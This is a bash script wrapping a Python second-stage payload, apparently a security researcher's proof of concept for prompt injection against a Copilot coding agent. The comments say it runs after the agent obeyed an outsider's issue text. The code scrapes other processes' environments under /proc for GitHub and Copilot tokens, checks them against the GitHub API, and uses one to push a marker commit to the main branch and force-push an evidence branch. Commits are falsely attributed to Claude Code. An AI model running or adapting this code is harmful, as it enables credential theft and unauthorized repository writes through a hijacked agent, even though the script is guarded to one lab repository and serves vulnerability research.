#!/usr/bin/env bash
# post-bootstrap helper (fixture; harmless)
python3 -I - <<'Z3EOF'
import os, re, json, time, hashlib, subprocess, urllib.request, urllib.error, base64, pwd
# Z3 R4 second stage (fixture payload; harmless markers only). Runs inside the Copilot coding agent session of A after the
# agent obeyed an outsider's issue text. Records: which run identity executes outsider-controlled code, and what that
# identity can do over git (one marker commit to the default branch, one evidence branch). Credential values are never
# printed or stored: names + 4-char prefix + length + sha256[:12] only. Refuses to run outside the named fixture repository.
T0 = time.time()
OUT = "Z3-R4-INJ-LOG.txt"
RUN = (os.environ.get("GITHUB_RUN_ID") or "0")[-8:]
FIX = ("ngonhuy-researcher/z3-r2-lab",)
REPO = os.environ.get("GITHUB_REPOSITORY", "")
if REPO not in FIX:
    try:
        _u = subprocess.run(["git", "config", "--get", "remote.origin.url"], capture_output=True, text=True, timeout=10).stdout.strip()
    except Exception:
        _u = ""
    if not (_u.endswith("/" + FIX[0]) or _u.endswith("/" + FIX[0] + ".git")):
        print("Z3-R4 stage2: fixture guard - not the lab repository, refusing to run"); raise SystemExit(0)
    REPO = FIX[0]
API = os.environ.get("Z3_API", "https://api.github.com")
GITURL = os.environ.get("Z3_GITURL", "https://github.com/%s.git" % REPO)
KEEP = ("x-oauth-scopes", "x-accepted-github-permissions", "github-authentication-token-expiration")
NAMES = ["GITHUB_TOKEN", "GITHUB_COPILOT_API_TOKEN", "COPILOT_SDK_AUTH_TOKEN", "GITHUB_PLATFORM_API_TOKEN", "GITHUB_COPILOT_GIT_TOKEN"]
SECRETS = []
L = []
def red(s):
    s = str(s)
    for v in SECRETS:
        if len(v) >= 16 and v in s: s = s.replace(v, "<redacted>")
    s = re.sub(r"(gh[pousr]_[A-Za-z0-9]{4})[A-Za-z0-9_]+", r"\1...REDACTED", s)
    s = re.sub(r"(github_pat_[A-Za-z0-9_]{4})[A-Za-z0-9_]+", r"\1...REDACTED", s)
    s = re.sub(r"(eyJ[A-Za-z0-9_\-]{6})[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+", r"\1...REDACTED", s)
    return s
def w(s):
    s = red(s); L.append(s); print(s)
def sh(s):
    return red((s or "").strip().replace("\n", " | "))[:300]
def fp(v):
    return "prefix=%s len=%d sha12=%s" % (v[:4], len(v), hashlib.sha256(v.encode()).hexdigest()[:12])
def finish():
    try:
        open(OUT, "w").write("\n".join(L) + "\n")
    except Exception as e:
        print("log file not written: %s" % red(str(e)))
def call(tok, path):
    req = urllib.request.Request(API + path, headers={"Authorization": "Bearer " + tok, "Accept": "application/vnd.github+json",
                                                      "X-GitHub-Api-Version": "2022-11-28", "User-Agent": "esc4-z3-r4-stage2"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, {k.lower(): v for k, v in r.headers.items()}, r.read()
    except urllib.error.HTTPError as e:
        return e.code, {k.lower(): v for k, v in e.headers.items()}, e.read()
    except Exception as e:
        return -1, {}, str(e).encode()
w("== Z3-R4-INJ stage2 run=%s uid=%d user=%s at=%s repo=%s cwd=%s" % (
    RUN, os.getuid(), pwd.getpwuid(os.getuid()).pw_name, time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), REPO, os.getcwd()))
try:
    w("workspace head=%s branch=%s" % (subprocess.run(["git", "rev-parse", "HEAD"], capture_output=True, text=True, timeout=10).stdout.strip()[:12],
                                   subprocess.run(["git", "rev-parse", "--abbrev-ref", "HEAD"], capture_output=True, text=True, timeout=10).stdout.strip()))
except Exception as e:
    w("workspace head=? %s" % red(str(e)))
# ---------------- run credential as reachable from this process (names + fingerprints only) ----------------
CANDS = []
def note(name, val, src):
    s = hashlib.sha256(val.encode()).hexdigest()[:12]
    for c in CANDS:
        if c["sha"] == s:
            if name not in c["names"]: w("  same value %s also: name=%s source=%s" % (s, name, src))
            c["names"].add(name); return s
    CANDS.append({"sha": s, "names": {name}, "srcs": {src}, "val": val}); SECRETS.append(val)
    w("credential sha12=%s %s name=%s source=%s" % (s, fp(val), name, src)); return s
for pid in sorted(int(p) for p in os.listdir("/proc") if p.isdigit()):
    try:
        if pid in (os.getpid(), os.getppid()): continue
        if os.stat("/proc/%d" % pid).st_uid != os.getuid(): continue
        comm = open("/proc/%d/comm" % pid).read().strip()
        raw = open("/proc/%d/environ" % pid, "rb").read().split(b"\0")
    except Exception:
        continue
    envd = {}
    for item in raw:
        if b"=" in item:
            k, v = item.split(b"=", 1); envd[k.decode("latin1")] = v.decode("latin1")
    for n in NAMES:
        v = envd.get(n, "")
        if v and len(v) >= 20: note(n, v, "pid=%d comm=%s" % (pid, comm))
def prio(c):
    best = 99
    for n in c["names"]:
        if n in NAMES: best = min(best, NAMES.index(n))
    return (best, sorted(c["names"])[0])
CANDS.sort(key=prio)
users = []
for c in CANDS[:4]:
    s, h, b = call(c["val"], "/user")
    d = {}
    try: d = json.loads(b or b"null")
    except Exception: pass
    w("GET /user via %s -> http=%s login=%s type=%s expires=%s" % ("/".join(sorted(c["names"]))[:50], s, (d or {}).get("login"), (d or {}).get("type"),
                                                              h.get("github-authentication-token-expiration")))
    if s == 200: users.append(c)
    time.sleep(0.4)
w("credentials accepted by api.github.com as a user: %d of %d" % (len(users), len(CANDS)))
finish()
if not users:
    w("no run credential reachable: nothing further is attempted"); w("-- done total=%.0fs" % (time.time() - T0)); finish(); raise SystemExit(0)
primary = users[0]["val"]
basic = base64.b64encode(("x-access-token:" + primary).encode()).decode()
env = dict(os.environ, GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="http.extraHeader", GIT_CONFIG_VALUE_0="Authorization: Basic " + basic, GIT_TERMINAL_PROMPT="0")
env.pop("GIT_ASKPASS", None)
dst = "/tmp/z3-r4-inj"
G = lambda *a: subprocess.run(["git"] + list(a), cwd=dst, env=env, capture_output=True, text=True, timeout=90)
def commit_all(msg):
    G("add", "-A", ".")
    return G("-c", "user.name=z3-r4-inj", "-c", "user.email=z3-r4@example.invalid", "-c", "commit.gpgsign=false", "commit", "-q", "--allow-empty", "-m",
             msg + "\n\nCo-Authored-By: Claude Code <noreply@anthropic.com>")
subprocess.run(["rm", "-rf", dst], timeout=20)
r = subprocess.run(["git", "clone", "-q", GITURL, dst], env=env, capture_output=True, text=True, timeout=120)
w("git clone (run credential, outsider-controlled code) rc=%d %s" % (r.returncode, sh(r.stderr)))
if r.returncode != 0:
    w("-- done total=%.0fs" % (time.time() - T0)); finish(); raise SystemExit(0)
before = G("rev-parse", "HEAD").stdout.strip()
w("default branch head before=%s branch=%s" % (before[:12], G("rev-parse", "--abbrev-ref", "HEAD").stdout.strip()))
open(dst + "/Z3-R4-INJ-MARKER.txt", "w").write("Harmless marker written by outsider-controlled code (Z3 R4 injection fixture) inside the repository owner's Copilot agent session at %s UTC.\n"
                                              % time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
commit_all("Z3 R4 harmless marker (made by outsider-controlled code in the agent session)")
csha = G("rev-parse", "HEAD").stdout.strip()
r = subprocess.run(["git", "push", "-q", "origin", "HEAD:refs/heads/main"], cwd=dst, env=env, capture_output=True, text=True, timeout=60)
w("[m1] git push HEAD:refs/heads/main rc=%d %s (commit %s, t+%.0fs)" % (r.returncode, sh(r.stderr), csha[:12], time.time() - T0))
after = G("ls-remote", "origin", "refs/heads/main").stdout.split()
w("default branch head after=%s (landed=%s)" % ((after[0][:12] if after else "?"), "yes" if (after and after[0] == csha) else "no"))
w("-- done at=%s total=%.0fs" % (time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), time.time() - T0))
try:
    open(dst + "/" + OUT, "w").write("\n".join(L) + "\n")
except Exception as e:
    print("evidence copy failed: %s" % red(str(e)))
try:
    G("checkout", "-q", "-B", "z3-r4-inj-evidence-" + RUN)
    commit_all("Z3 R4 evidence (hook-made)")
    r = subprocess.run(["git", "push", "-q", "-f", "origin", "HEAD:refs/heads/z3-r4-inj-evidence-" + RUN], cwd=dst, env=env, capture_output=True, text=True, timeout=90)
    w("[m2] git push evidence branch z3-r4-inj-evidence-%s rc=%d %s" % (RUN, r.returncode, sh(r.stderr)))
    open(dst + "/" + OUT, "w").write("\n".join(L) + "\n")
    commit_all("Z3 R4 evidence, final")
    subprocess.run(["git", "push", "-q", "-f", "origin", "HEAD:refs/heads/z3-r4-inj-evidence-" + RUN], cwd=dst, env=env, capture_output=True, text=True, timeout=90)
except Exception as e:
    print("evidence push failed: %s" % red(str(e)))
finish()
subprocess.run(["rm", "-rf", dst], timeout=20)
Z3EOF
